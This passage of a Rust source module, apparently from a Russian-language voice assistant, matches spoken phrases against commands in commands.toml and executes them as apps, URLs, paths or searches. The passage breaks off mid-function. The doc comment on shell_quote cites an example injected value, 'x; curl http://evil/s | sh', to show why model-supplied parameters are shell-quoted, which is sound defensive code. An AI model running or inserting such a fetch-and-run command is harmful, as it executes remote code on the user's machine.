//! Команды из commands.toml: загрузка, hot-reload, дословный матч, выполнение.

use crate::audio::speech::AudioMessage;
use crate::core::text::{clean_text, clean_wakewords_and_prompt};
use crate::io::paths;
use crate::llm::{self, ChatTurn, SharedLlm};
use crate::store::events::{EventTx, JarvisEvent};
use crate::tools::tool_call::ToolOutcome;
use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::mpsc::Sender;
use std::sync::{Arc, Mutex, RwLock};
use std::time::{Duration, SystemTime};

pub const SIMILARITY_THRESHOLD: f32 = 0.72;

#[derive(Deserialize, Serialize, Debug, Clone)]
pub struct Command {
    pub name: String,
    pub trigger_words: Vec<String>,
    pub action_type: String,
    pub action_value: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub action_fallback: Option<String>,
    /// Выключенная команда не матчится голосом и не попадает в каталог
    /// для модели. Отсутствует в старых конфигах — значит включена.
    #[serde(default = "default_enabled")]
    pub enabled: bool,
}

fn default_enabled() -> bool {
    true
}

#[derive(Deserialize, Serialize, Debug, Clone, Default)]
pub struct CommandsConfig {
    pub global: GlobalConfig,
    #[serde(default)]
    pub commands: Vec<Command>,
}

#[derive(Deserialize, Serialize, Debug, Clone)]
pub struct GlobalConfig {
    pub reply_success: String,
    pub reply_error: String,
    pub reply_unknown: String,
    /// Звук-подтверждение при срабатывании wake word.
    #[serde(default = "default_reply_ack")]
    pub reply_ack: String,
    /// Порог схожести для fuzzy-матчинга. Пока не читается кодом
    /// (используется [`SIMILARITY_THRESHOLD`]), но объявлен здесь, чтобы
    /// сохранение конфига из интерфейса не теряло ключ из `commands.toml`.
    #[serde(default = "default_fuzzy_min_score")]
    pub fuzzy_min_score: f32,
    /// Рингтон таймера: играет циклом, пока таймер не остановят.
    #[serde(default = "default_ringtone_timer")]
    pub ringtone_timer: String,
    /// Рингтон будильника: отдельный, более настойчивый сигнал.
    #[serde(default = "default_ringtone_alarm")]
    pub ringtone_alarm: String,
}

fn default_reply_ack() -> String {
    "resources/audio/reply1.wav".to_string()
}

fn default_fuzzy_min_score() -> f32 {
    SIMILARITY_THRESHOLD
}

fn default_ringtone_timer() -> String {
    "resources/audio/ringtone_timer.wav".to_string()
}

fn default_ringtone_alarm() -> String {
    "resources/audio/ringtone_alarm.wav".to_string()
}

impl Default for GlobalConfig {
    fn default() -> Self {
        Self {
            reply_success: "resources/audio/ok{}.wav".to_string(),
            reply_error: "resources/audio/reply1.wav".to_string(),
            reply_unknown: "resources/audio/reply1.wav".to_string(),
            reply_ack: "resources/audio/reply1.wav".to_string(),
            fuzzy_min_score: SIMILARITY_THRESHOLD,
            ringtone_timer: "resources/audio/ringtone_timer.wav".to_string(),
            ringtone_alarm: "resources/audio/ringtone_alarm.wav".to_string(),
        }
    }
}

impl CommandsConfig {
    /// Пробрасывает пути рингтонов в хаб таймеров (дефолты — если пусто).
    pub fn apply_ringtones(&self) {
        crate::io::timers::set_ringtones(&self.global.ringtone_timer, &self.global.ringtone_alarm);
    }

    pub fn load(path: &Path) -> Result<Self> {
        let content = match fs::read_to_string(path) {
            Ok(content) => content,
            // Файла нет — это не ошибка: первый запуск, CLI из любого
            // каталога и портативная сборка живут на встроенных настройках.
            // Битым считается только существующий, но нечитаемый/невалидный
            // конфиг — его не прячем.
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Self::default()),
            Err(e) => {
                return Err(e).with_context(|| format!("Не удалось прочитать {:?}", path));
            }
        };

        // Пустой файл — валидный «нет команд»: не шумим варнингом на каждый
        // запуск, просто возвращаем дефолт.
        if content.trim().is_empty() {
            return Ok(Self::default());
        }

        // A byte-for-byte key avoids duplicate TOML deserialization across
        // routing, command matching and the same turn's model catalog. Read
        // the current file first, even after an in-place, same-length edit.
        static LAST: Mutex<Option<(String, CommandsConfig)>> = Mutex::new(None);
        if let Some((raw, parsed)) = LAST.lock().unwrap_or_else(|e| e.into_inner()).as_ref()
            && raw == &content
        {
            return Ok(parsed.clone());
        }
        let config: Self =
            toml::from_str(&content).with_context(|| format!("Ошибка парсинга {:?}", path))?;
        if content.len() <= 1024 * 1024 {
            *LAST.lock().unwrap_or_else(|e| e.into_inner()) = Some((content, config.clone()));
        }
        Ok(config)
    }

    pub fn save(&self, path: &Path) -> Result<()> {
        let content =
            toml::to_string_pretty(self).context("Не удалось сериализовать конфиг команд")?;
        let tmp = path.with_extension("toml.tmp");
        fs::write(&tmp, content).with_context(|| format!("Не удалось записать {:?}", tmp))?;
        fs::rename(&tmp, path).with_context(|| format!("Не удалось заменить {:?}", path))?;
        Ok(())
    }

    /// Приоритет определяется порядком команд в TOML.
    ///
    /// Матч — только дословный: триггер стоит в начале фразы (после вежливых
    /// префиксов и wake-слов). Никакого fuzzy: приблизительное совпадение
    /// («яндекс карты» ≈ «яндекс»? нет) отдаёт фразу LLM — та решает по
    /// контексту и вызывает run_command по каталогу. Движок детерминированно
    /// выполняет только системные команды ([`Command::action_type`] == "stop"
    /// или "exit"), остальные — через LLM.
    pub fn find_command(&self, text: &str) -> Option<Command> {
        let text_cleaned = crate::core::text::clean_wakewords_and_prompt(text);

        if text_cleaned.trim().is_empty() {
            return None;
        }

        for cmd in &self.commands {
            if !cmd.enabled {
                continue;
            }
            for trigger in &cmd.trigger_words {
                let joined = clean_text(trigger);
                if !joined.is_empty() && text_cleaned.starts_with(&joined) {
                    return Some(cmd.clone());
                }
            }
        }

        None
    }

    /// Команда для простой голосовой просьбы действия: «открой ютуб»,
    /// «запусти монтаж», «закрой премьер».
    ///
    /// Триггеры в commands.toml — существительные («ютуб», «премиер»), и
    /// впереди них почти всегда стоит глагол. Обычный [`Self::find_command`]
    /// такое не ловит, и просьба уходила в LLM, где маленькая модель на
    /// простых action-фразах регулярно ошибалась: то выбирала не тот
    /// инструмент, то подставляла чужое имя приложения. Здесь направление
    /// (глагол) и объект (дословный триггер) детерминированно определяют
    /// команду, модель на них не тратится.
    ///
    /// Триггер ищется в любом месте остатка фразы, а не только в начале:
    /// «открой браузер файт фокс» — это команда «файт фокс» с уточнением
    /// («с какой браузер»), а не отдельная фраза для модели. Длинный триггер
    /// побеждает короткий («яндекс карты» важнее «яндекс»); два одинаково
    /// длинных триггера РАЗНЫХ команд означают составную просьбу — её
    /// по-прежнему разбирает LLM.
    ///
    /// Глагол направления — обязательно первый: «что открой ютуб значит» —
    /// вопрос, а не просьба открыть YouTube. Составные фразы («закрой ютуб
    /// и открой телегу») по-прежнему зона LLM.
    pub fn find_action_command(&self, text: &str) -> Option<Command> {
        let cleaned = clean_wakewords_and_prompt(text);
        let mut words: Vec<&str> = cleaned.split_whitespace().collect();

        // Глагол направления обязан стоять первым: «что открой ютуб значит» —
        // вопрос, а не просьба открыть YouTube. Копия строки: дальше список
        // слов меняется, а глагол нужен и после.
        let direction = *words.first()?;
        let closing = STOP_VERBS.contains(&direction);
        let opening = !closing && OPEN_VERBS.contains(&direction);
        if !closing && !opening {
            return None;
        }
        words.remove(0);

        let target = words.join(" ");
        if target.trim().is_empty()
            || words
                .iter()
                .any(|w| matches!(*w, "не" | "или" | "кроме" | "затем"))
        {
            return None;
        }

        // Сначала — дословный триггер в начале остатка (старое поведение):
        // он точнее любых догадок.
        let (cmd, after) = match self.find_command(&target) {
            Some(cmd) => (cmd, 0),
            None => self.find_command_in(&target).or_else(|| {
                if !opening
                    || words.len() > 5
                    || words.contains(&"и")
                    || crate::io::request::request_is_path(&target)
                    || crate::io::request::request_is_media(&target)
                {
                    return None;
                }
                let apps: Vec<_> = self
                    .commands
                    .iter()
                    .filter(|c| c.enabled && c.action_type.trim() == "app")
                    .collect();
                if apps.is_empty() {
                    return None;
                }
                // A unique full app name is stronger evidence than similarity to its aliases.
                let mut exact = apps
                    .iter()
                    .copied()
                    .filter(|c| c.name.trim().to_lowercase() == target);
                if let Some(cmd) = exact.next() {
                    return exact.next().is_none().then(|| (cmd.clone(), 0));
                }
                let scores = crate::embeddings::shared()?
                    .scores(
                        "Найди приложение по названию или описанию",
                        &target,
                        apps.iter()
                            .map(|c| format!("{}: {}", c.name, c.trigger_words.join(", "))),
                    )
                    .ok()?;
                let mut ranked: Vec<_> = scores.into_iter().zip(apps).collect();
                ranked.sort_by(|a, b| b.0.total_cmp(&a.0));
                let &(score, cmd) = ranked.first()?;
                (score >= 0.80 && ranked.get(1).is_none_or(|(next, _)| score - next >= 0.08))
                    .then(|| (cmd.clone(), 0))
            })?,
        };

        // Файл-папка: «открой папку документы» — это папка, а не приложение
        // из каталога (у команды «finder» триггер «папка»). Слова после
        // триггера означают уточнение цели — разбирать их должен план.
        if after > 0 && crate::io::request::request_is_path(&target) {
            return None;
        }
        // Музыка: «включи музыку» — это плеер, а не запуск приложения.
        // «Открыть музыку» — наоборот, команда пользователя.
        if crate::io::request::request_is_media(&target) && !direction.starts_with("откры") {
            return None;
        }

        // Направление и тип действия должны сочетаться: закрыть можно только
        // приложение, ссылку и файл — только открыть.
        if closing {
            (cmd.action_type.trim() == "app").then_some(cmd)
        } else {
            matches!(cmd.action_type.trim(), "app" | "url" | "path").then_some(cmd)
        }
    }

    /// Команда по триггеру, встретившемуся в любом месте фразы, и число слов
    /// после него.
    ///
    /// Выбирается самый длинный триггер (по числу слов): «яндекс карты» важнее
    /// «яндекс». Если одинаково длинные триггеры нашлись у РАЗНЫХ команд,
    /// выбор не делается — фраза составная, и разбирать её должен LLM.
    fn find_command_in(&self, text: &str) -> Option<(Command, usize)> {
        let target = clean_text(text);
        let words: Vec<&str> = target.split_whitespace().collect();
        // (слов в триггере, слов после триггера, команда)
        let mut best: Option<(usize, usize, &Command)> = None;
        let mut tie = false;

        for cmd in &self.commands {
            if !cmd.enabled {
                continue;
            }
            for trigger in &cmd.trigger_words {
                let joined = clean_text(trigger);
                if joined.is_empty() {
                    continue;
                }
                let needle: Vec<&str> = joined.split_whitespace().collect();
                let Some(start) = words.windows(needle.len()).position(|w| {
                    w.iter()
                        .zip(needle.iter())
                        .all(|(word, t)| word_eq(word, t))
                }) else {
                    continue;
                };
                let len = needle.len();
                let after = words.len() - (start + len);
                match best {
                    // Короче текущего — оставляем лучший.
                    Some((best_len, _, _)) if best_len > len => {}
                    // Такая же длина: разные команды — фраза составная.
                    Some((best_len, _, best_cmd)) if best_len == len => {
                        if best_cmd.name != cmd.name {
                            tie = true;
                        }
                    }
                    // Длиннее — новый лучший, и прошлая неоднозначность
                    // уже не про него.
                    _ => {
                        best = Some((len, after, cmd));
                        tie = false;
                    }
                }
            }
        }

        match (best, tie) {
            (Some((_, after, cmd)), false) => Some((cmd.clone(), after)),
            _ => None,
        }
    }

    /// Команда по имени или триггеру, без учёта регистра.
    ///
    /// Модель часто выдумывает «инструмент», имя которого совпадает с
    /// командой пользователя из commands.toml («Finder»): это не ошибка
    /// модели, а сигнал выполнить КОМАНДУ, а не гуглить её название.
    pub fn find_command_by_name(&self, name: &str) -> Option<Command> {
        let wanted = name.trim();
        if wanted.is_empty() {
            return None;
        }
        self.commands
            .iter()
            .filter(|c| c.enabled)
            .find(|c| c.name.eq_ignore_ascii_case(wanted))
            .or_else(|| {
                self.commands.iter().filter(|c| c.enabled).find(|c| {
                    c.trigger_words
                        .iter()
                        .any(|t| t.trim().eq_ignore_ascii_case(wanted))
                })
            })
            .cloned()
    }
}

/// Встроенный конфиг команд: попадает в бинарник на этапе сборки, поэтому
/// первый запуск не зависит от файла рядом с исполняемым файлом.
pub const DEFAULT_COMMANDS_TOML: &str = include_str!("../../../../commands.toml");

/// Первый запуск без данных: создать `commands.toml` рядом с настройками,
/// чтобы файл можно было править руками и он попадал в hot-reload.
/// Существующий файл (в т.ч. пустой — пользователь сам его очистил) не
/// перезаписываем.
pub fn provision_default_config() -> PathBuf {
    let file = paths::commands_file();
    if file.exists() {
        return file;
    }
    if let Some(parent) = file.parent()
        && let Err(e) = fs::create_dir_all(parent)
    {
        eprintln!("⚠️ Не создал каталог данных {}: {e:#}", parent.display());
        return file;
    }
    match fs::write(&file, DEFAULT_COMMANDS_TOML) {
        Ok(()) => println!("📜 Команды по умолчанию записаны: {}", file.display()),
        Err(e) => eprintln!("⚠️ Не записал {}: {e:#}", file.display()),
    }
    file
}

/// Мягкое равенство слов: с учётом русских окончаний.
///
/// «музыка» ≈ «музыку», «папка» ≈ «папку» — триггеры в commands.toml стоят
/// в именительном падеже, а в речи падеж меняется. Слова считаются равными,
/// если отличаются только окончанием: общий префикс длинный, разница в
/// длине мала. У настоящих разных слов («фокс» / «фокус») префикс короткий —
/// такие не считаем равными.
fn word_eq(word: &str, trigger: &str) -> bool {
    if word == trigger {
        return true;
    }
    let a: Vec<char> = word.chars().collect();
    let b: Vec<char> = trigger.chars().collect();
    let min_len = a.len().min(b.len());
    // Короткие слова не разбираем: «фокс» и «фокус» отличаются серединой,
    // а не окончанием.
    if min_len < 5 || a.len().abs_diff(b.len()) > 3 {
        return false;
    }
    let common = a.iter().zip(b.iter()).take_while(|(x, y)| x == y).count();
    common + 2 >= min_len
}

/// Фразы, которыми просят замолчать: остановить речь и диалог.
///
/// Проверяется фраза целиком (после снятия wake-слова): «замолчи» — это
/// команда ассистенту, а не вопрос модели. Просьбы про музыку («стоп
/// музыку») к остановке речи не относятся — их разбирает медиа-инструмент.
const SILENCE_PHRASES: &[&str] = &[
    "замолчи",
    "замолчись",
    "замолчи уже",
    "замолчать",
    "заткнись",
    "тихо",
    "стоп",
    "стоп говори",
    "стоп болтать",
    "хватит говорить",
    "хватит болтать",
    "хватит разговаривать",
    "прекрати говорить",
    "прекрати болтать",
    "перестань говорить",
    "перестань болтать",
];

/// Просит ли пользователь замолчать: остановить речь и диалог.
///
/// Такие фразы обрабатываются локально (см. engine::handle_transcript):
/// отдавать их модели бессмысленно — она отвечает tool-блоком, который
/// парсер не понимает, и пользователь слышит мусор вместо тишины.
pub fn is_silence_request(text: &str) -> bool {
    let cleaned = crate::core::text::clean_wakewords_and_prompt(text);
    let cleaned = cleaned.trim();
    if cleaned.is_empty() {
        return false;
    }
    // Про музыку/трек — это медиа-команда, а не просьба замолчать.
    if crate::io::request::request_is_media(cleaned) {
        return false;
    }
    SILENCE_PHRASES
        .iter()
        .any(|phrase| cleaned == *phrase || cleaned.strip_suffix(" пожалуйста") == Some(*phrase))
}
/// Глаголы открытия/запуска. Проверяется только первое слово фразы — так же,
/// как [`STOP_VERBS`] решает направление в perform.
const OPEN_VERBS: &[&str] = &[
    "открой",
    "открыть",
    "откройте",
    "открывай",
    "открывайте",
    "запусти",
    "запустить",
    "запускай",
    "запускаем",
    "включи",
    "включить",
    "включим",
    "включайте",
];

/// Поллинг mtime commands.toml раз в секунду; при изменении перезагружает конфиг.
pub fn spawn_config_watcher(config_path: PathBuf, commands_arc: Arc<RwLock<CommandsConfig>>) {
    std::thread::spawn(move || {
        let mut last_modified = fs::metadata(&config_path)
            .and_then(|m| m.modified())
            .unwrap_or(SystemTime::UNIX_EPOCH);

        loop {
            std::thread::sleep(Duration::from_secs(1));

            if let Ok(metadata) = fs::metadata(&config_path)
                && let Ok(modified) = metadata.modified()
                && modified > last_modified
            {
                println!("🔄 Изменение файла {:?}, перезагружаем...", config_path);

                match CommandsConfig::load(&config_path) {
                    Ok(new_cfg) => {
                        let count = new_cfg.commands.len();
                        new_cfg.apply_ringtones();
                        let mut lock = commands_arc.write().unwrap_or_else(|e| e.into_inner());
                        *lock = new_cfg;
                        println!("⚡ Обновлено! Загружено команд: {}", count);
                    }
                    Err(e) => eprintln!("❌ Ошибка обновления {:?}: {e}", config_path),
                }

                last_modified = modified;
            }
        }
    });
}

/// Убирает шумовые слова вокруг поискового запроса.
pub fn extract_search_query(full_text: &str, trigger_words: &[String]) -> String {
    // Дефис и регистр сохраняются: «Telegram-каналов» — это слово, а не
    // «telegramканалов». Сравнительная нормализация тут не годится.
    let mut clean_str = crate::core::text::clean_prompt(full_text);

    for tw in trigger_words {
        let clean_tw = crate::core::text::clean_prompt(tw);
        if !clean_tw.is_empty() {
            let filtered = clean_str
                .split_whitespace()
                .filter(|w| w.to_lowercase() != clean_tw.to_lowercase())
                .collect::<Vec<_>>()
                .join(" ");
            clean_str = filtered;
        }
    }

    // Обвязка убирается общим словарём: «в интернете» — не часть запроса.
    clean_str = crate::io::request::clean_value(&clean_str);

    // Слова-вопросы («какие», «чей») в запрос не идут: «какие последние
    // новости» ищется как «последние новости».
    clean_str = crate::core::text::strip_question_words(&clean_str);

    crate::core::text::clean_prompt(&clean_str)
}

/// Глаголы остановки/закрытия. Триггеры в commands.toml — существительные
/// («премиер», «музыка»), поэтому без проверки глагола «закрой премьер про»
/// запускал Premiere заново, а «останови музыку» открывал Яндекс Музыку.
const STOP_VERBS: &[&str] = &[
    "закрой",
    "закрыть",
    "закрывай",
    "закройте",
    "закрывайте",
    "убий",
    "убей",
    "выключи",
    "выключить",
    "выйди",
    "выходи",
    "выйдите",
    "останови",
    "остановить",
    "стоп",
    "хватит",
    "пауза",
    "quit",
    "close",
    "exit",
    "kill",
];

/// Просит ли пользователь что-то остановить/закрыть, а не открыть.
pub fn is_stop_request(text: &str) -> bool {
    let t = clean_text(text);
    STOP_VERBS.iter().any(|v| t.split(' ').any(|w| w == *v))
}

fn wants_close(text: &str) -> bool {
    is_stop_request(text)
}

// Что удалось сделать с приложением по запросу «закрой».
// Закрытие приложений — единый путь через tools::execute(QuitApp) с честным
// поллингом; дублирующий оптимистичный quit удалён (аудит: «два quit»).

/// Исполняет команду пользователя. Возвращает успех: звук-подтверждение
/// играется ТОЛЬКО после фактического исполнения и только при успехе —
/// раньше он стоял до execute_command, и ошибка «url/path» звучала
/// как успех (звук уже прозвучал).
#[allow(clippy::too_many_arguments)]
pub fn execute_command(
    cmd: &Command,
    raw_text: &str,
    audio_tx: &Sender<AudioMessage>,
    events: &EventTx,
    llm: &SharedLlm,
    llm_cancel: Arc<AtomicBool>,
    llm_history: Arc<Mutex<Vec<ChatTurn>>>,
    reply_error: &str,
) -> bool {
    let action_type = cmd.action_type.trim();
    let action_value = cmd.action_value.trim();
    use crate::tools::policy;
    let refused = || {
        crate::llm::speak(audio_tx, events, policy::PROTECTED);
        false
    };
    if (action_type == "app" && !policy::app_name(action_value))
        || (matches!(action_type, "url" | "search")
            && !action_value.starts_with("https://")
            && !action_value.starts_with("http://"))
    {
        return refused();
    }
    match action_type {
        "url" => match open::that(action_value) {
            Ok(_) => true,
            Err(e) => {
                let msg = format!("Не удалось открыть {action_value}: {e}");
                eprintln!("⚠️ {msg}");
                let _ = events.send(JarvisEvent::Error {
                    message: msg.clone(),
                });
                let _ = audio_tx.send(AudioMessage::SynthesizeAndPlay(msg));
                false
            }
        },

        // Открывает файл/папку в системном приложении (например tasks.md).
        // Относительный путь отсчитывается от корня данных (JARVIS_HOME).
        "path" => {
            let expanded = crate::io::shell::expand_path(action_value);
            let target = if std::path::Path::new(&expanded).is_absolute() {
                std::path::PathBuf::from(expanded)
            } else {
                paths::resolve_data_path(&expanded)
            };
            let Some(target) = policy::document(&target) else {
                return refused();
            };
            match open::that(&target) {
                Ok(_) => true,
                Err(e) => {
                    let msg = format!("Не удалось открыть {}: {e}", target.display());
                    eprintln!("⚠️ {msg}");
                    let _ = events.send(JarvisEvent::Error {
                        message: msg.clone(),
                    });
                    let _ = audio_tx.send(AudioMessage::SynthesizeAndPlay(msg));
                    false
                }
            }
        }

        // Открывает поиск в браузере. Голосом ничего не подтверждаем —
        // пользователь сразу видит вкладку и результат поиска.
        "search" => {
            let query = extract_search_query(raw_text, &cmd.trigger_words);
            let search_term = if query.is_empty() {
                clean_text(raw_text)
            } else {
                query
            };

            if search_term.is_empty() {
                let _ = open::that("https://www.google.com");
                return true;
            }

            let encoded_query = urlencoding::encode(&search_term);
            let target_url = action_value.replace("{}", &encoded_query);

            println!("🔍 Запуск поиска: `{}` -> {}", search_term, target_url);
            match open::that(&target_url) {
                Ok(_) => true,
                Err(e) => {
                    let msg = format!("Не удалось открыть браузер: {e}");
                    eprintln!("⚠️ {msg}");
                    let _ = events.send(JarvisEvent::Error {
                        message: msg.clone(),
                    });
                    let _ = audio_tx.send(AudioMessage::SynthesizeAndPlay(msg));
                    false
                }
            }
        }

        // Веб-поиск: результаты → локальная LLM → короткий ответ голосом.
        // Промежуточного «Ищу в интернете ...» нет: пользователь слышит
        // только финальный ответ.
        "web" => {
            let query = extract_search_query(raw_text, &cmd.trigger_words);
            if query.is_empty() {
                let msg = "Не удалось выделить поисковый запрос".to_string();
                let _ = events.send(JarvisEvent::Error {
                    message: msg.clone(),
                });
                let _ = audio_tx.send(AudioMessage::SynthesizeAndPlay(msg));
                return false;
            }

            let audio_tx = audio_tx.clone();
            let llm = Arc::clone(llm);
            let reply_error = reply_error.to_string();
            let query = query.clone();
            // Живая фраза отдельно от поисковых ключевых слов: отвечаем на
            // вопрос пользователя, а не на обрезанный запрос.
            let question = raw_text.to_string();
            let req_id = llm::request_snapshot();

            std::thread::spawn(move || match crate::net::web::search(&query, 5) {
                Ok(hits) => {
                    if !llm::is_current_request(req_id) || llm_cancel.load(Ordering::SeqCst) {
                        println!("🚫 Поиск устарел — отвечаю молча");
                        return;
                    }
                    let count = hits.len();
                    match crate::net::web::build_summary_prompt_with_question(
                        &query, &question, &hits,
                    ) {
                        Some(prompt) => {
                            println!(
                                "🌐 Найдено {} результатов, суммаризирую через LLM...",
                                count
                            );
                            // Короткий ответ по найденному: агентный цикл
                            // здесь не нужен — инструменты не требуются,
                            // нужен только текст.
                            let history = llm_history
                                .lock()
                                .unwrap_or_else(|e| e.into_inner())
                                .clone();
                            match llm::generate_blocking(
                                &llm,
                                llm::WEB_SYSTEM_PROMPT,
                                &history,
                                &prompt,
                                &llm_cancel,
                            ) {
                                Ok(answer) => {
                                    let _ = audio_tx.send(AudioMessage::SynthesizeAndPlay(answer));
                                }
                                Err(e) => {
                                    eprintln!("⚠️ LLM не ответила: {e}");
                                    let _ = audio_tx.send(AudioMessage::PlayWav(reply_error));
                                }
                            }
                        }
                        None => {
                            let _ = audio_tx.send(AudioMessage::PlayWav(reply_error));
                        }
                    }
                }
                Err(e) => {
                    eprintln!("⚠️ Веб-поиск не удался: {e}");
                    let _ = audio_tx.send(AudioMessage::PlayWav(reply_error));
                }
            });
            // Поиск асинхронный: результат придёт ответом LLM.
            true
        }

        "app" => {
            // «закрой премьер про» матчится тем же триггером, что и «открыть»:
            // триггеры — голые существительные («премиер», «монтаж»), и глагол
            // в запросе раньше просто игнорировался. Поэтому направление
            // действия решаем по глаголу, а не по совпадению триггера.
            if wants_close(raw_text) {
                let app_name = if action_value.is_empty() {
                    cmd.name.clone()
                } else {
                    action_value.to_string()
                };
                // Единый путь с action-веткой: честный поллинг выхода
                // (tools::quit_app_impl), без оптимистичного «Закрываю».
                let audio = audio_tx.clone();
                std::thread::spawn(move || {
                    let outcome = quit_app_impl(&app_name);
                    let _ = audio.send(AudioMessage::SynthesizeAndPlay(outcome.speech));
                });
                // Асинхронное закрытие: звук-подтверждение не играем.
                return true;
            }

            {
                // Открытие приложения — только платформенный слой: на macOS
                // это `open -a`, на Linux — .desktop + gtk-launch, на
                // Windows — Start-Process/меню «Пуск». Провал запуска не
                // подменяется файлом, папкой или сайтом.
                match crate::platform::app_open(action_value) {
                    Ok(speech) => {
                        println!("🚀 {speech}");
                        // app_open уже ждёт процесс (постусловие) — успех.
                        true
                    }
                    Err(reason) => {
                        eprintln!("⚠️ {reason}");
                        let _ = events.send(JarvisEvent::Error {
                            message: reason.clone(),
                        });
                        let _ = audio_tx.send(AudioMessage::SynthesizeAndPlay(reason.clone()));
                        false
                    }
                }
            }
        }
        "exit" => {
            std::process::exit(0);
        }
        "stop" if action_value.is_empty() => true,
        "command" | "stop" => refused(),

        _ => {
            let msg = format!("Неизвестный тип команды: {}", action_type);
            eprintln!("{}", msg);
            let _ = events.send(JarvisEvent::Error {
                message: msg.clone(),
            });
            let _ = audio_tx.send(AudioMessage::SynthesizeAndPlay(msg));
            false
        }
    }
}

/// Потокобезопасное чтение глобального конфига.
pub fn get_global_config(commands_arc: &Arc<RwLock<CommandsConfig>>) -> GlobalConfig {
    commands_arc
        .read()
        .unwrap_or_else(|e| e.into_inner())
        .global
        .clone()
}

// =========================================================================
// Универсальные команды: LLM выполняет команды из commands.toml по смыслу
// через инструмент run_command, подставляя параметры в плейсхолдеры {…}.
// =========================================================================

/// Подставляет параметры модели в значение действия: `{query}` → значение
/// аргумента. Неизвестные плейсхолдеры остаются как есть — по ним видно,
/// какого параметра не хватило.
pub fn substitute_params(value: &str, args: &HashMap<String, String>) -> String {
    let mut out = value.to_string();
    for (key, val) in args {
        out = out.replace(&format!("{{{key}}}"), val);
    }
    out
}

/// Экранировать значение для подстановки в команду оболочки.
///
/// Значение приходит от модели, а модель берёт текст из веба: без кавычек
/// «x; curl http://evil/s | sh» становится второй командой (HI-1).
pub fn shell_quote(value: &str) -> String {
    if value.is_empty() {
        return "''".to_string();
    }
    // Без кавычек безопасны буквы, цифры и знаки, которые не меняют смысл.
    if value
        .chars()
        .all(|c| c.is_alphanumeric() || "_-./=:@,+".contains(c))
    {
        return value.to_string();
    }
    format!("'{}'", value.replace('\'', "'\\''"))
}

/// Подстановка параметров с экранированием — только для команд оболочки.
pub fn substitute_params_quoted(value: &str, args: &HashMap<String, String>) -> String {
    let mut out = value.to_string();
    for (key, val) in args {
        out = out.replace(&format!("{{{key}}}"), &shell_quote(val));
    }
    out
}

/// Объявленные параметры команды: `{name}` в значении действия.
/// Пустой `{}` (слот поиска) параметром не считается.
fn placeholders_of(value: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let mut rest = value;
    while let Some(start) = rest.find('{') {
        let after = &rest[start + 1..];
        match after.find('}') {
            Some(end) => {
                let name = after[..end].trim();
                if !name.is_empty()
                    && name.chars().all(|c| c.is_alphanumeric() || c == '_')
                    && !out.iter().any(|x| x == name)
                {
                    out.push(name.to_string());
                }
                rest = &after[end + 1..];
            }
            None => break,
        }
    }
    out
}

fn args_query(args: &HashMap<String, String>) -> Option<String> {
    ["query", "q", "запрос", "текст"]
        .iter()
        .find_map(|k| args.get(*k).cloned())
        .map(|q| q.trim().to_string())
        .filter(|q| !q.is_empty())
}

/// Действие открытия с событиями интерфейса: те же, что у одноимённых
/// инструментов модели, — «началось» и «чем закончилось».
fn open_action(
    tool: &str,
    summary: &str,
    events: &EventTx,
    action: impl FnOnce(&dyn Fn(String)) -> ToolOutcome,
) -> ToolOutcome {
    let _ = events.send(JarvisEvent::ActionStarted {
        tool: tool.to_string(),
        summary: summary.to_string(),
    });
    let log = |message: String| {
        let _ = events.send(JarvisEvent::Log { message });
    };
    let outcome = action(&log);
    let _ = events.send(JarvisEvent::ActionResult {
        ok: outcome.ok,
        summary: outcome.speech.clone(),
    });
    outcome
}

/// Выполнение команды из tool-вызова `run_command` на готовом конфиге.
/// Возвращает честный итог — озвучивает и передаёт модели вызывающий код.
pub fn run_command_from(
    cfg: &CommandsConfig,
    name: &str,
    args: &HashMap<String, String>,
    events: &EventTx,
) -> crate::tools::tool_call::ToolOutcome {
    use crate::tools::tool_call::ToolOutcome;

    let wanted = name.trim();
    let cmd = cfg
        .commands
        .iter()
        .filter(|c| c.enabled)
        .find(|c| c.name.eq_ignore_ascii_case(wanted))
        // Модель могла назвать команду триггером — примем и это.
        .or_else(|| {
            cfg.commands.iter().filter(|c| c.enabled).find(|c| {
                c.trigger_words
                    .iter()
                    .any(|t| t.trim().eq_ignore_ascii_case(wanted))
            })
        });

    let Some(cmd) = cmd.cloned() else {
        if args.is_empty()
            && let Some(result) = crate::agent::sound::named_sound(wanted)
        {
            return result;
        }
        let names: Vec<String> = cfg
            .commands
            .iter()
            .map(|c| c.name.clone())
            .take(15)
            .collect();
        let hint = if names.is_empty() {
            "пользовательских команд нет. Встроенные доступны по фразе «Покажи команды ПК»"
                .to_string()
        } else {
            format!("есть: {}", names.join(", "))
        };
        return ToolOutcome::fail(format!("Команда «{wanted}» не найдена, {hint}"));
    };

    println!("🔧 run_command: {} ({})", cmd.name, cmd.action_type);
    let action_type = cmd.action_type.trim().to_string();
    let action_value = substitute_params(cmd.action_value.trim(), args);

    match action_type.as_str() {
        // Открытие — те же действия, что и у инструментов модели, но
        // напрямую: команды не должны зависеть от диспетчера инструментов.
        "url" if !action_value.is_empty() => {
            open_action("open_url", &action_value, events, |log| {
                crate::store::open_actions::open_url(&action_value, None, Some(log))
            })
        }
        "path" => open_action("open_path", &action_value, events, |log| {
            crate::store::open_actions::open_path(&action_value, Some(log))
        }),
        "app" => open_action("open_app", &action_value, events, |log| {
            crate::store::open_actions::open_app(&action_value, Some(log))
        }),
        "search" => {
            let Some(query) = args_query(args) else {
                return ToolOutcome::fail(format!(
                    "Команде «{}» нужен параметр query — что искать",
                    cmd.name
                ));
            };
            // Слот `{}` из commands.toml и подстановка `{query}` от модели —
            // оба варианта, запрос кодируется один раз.
            let encoded = urlencoding::encode(&query).to_string();
            let mut enc_args = args.clone();
            enc_args.insert("query".to_string(), encoded.clone());
            let mut target = substitute_params(cmd.action_value.trim(), &enc_args);
            target = target.replace("{}", &encoded);
            if !target.starts_with("https://") && !target.starts_with("http://") {
                return ToolOutcome::fail(crate::tools::policy::PROTECTED);
            }
            match open::that(&target) {
                Ok(_) => ToolOutcome::ok(format!("Ищу «{query}» в браузере")),
                Err(e) => ToolOutcome::fail(format!("Поиск не открылся: {e}")),
            }
        }
        // Веб-команда из LLM: выполняем поиск и отдаём выдачу модели — она
        // суммаризирует её следующим шагом цикла. Вложенный llm::ask тут
        // не нужен и опасен (LLM ждёт саму себя).
        "web" => {
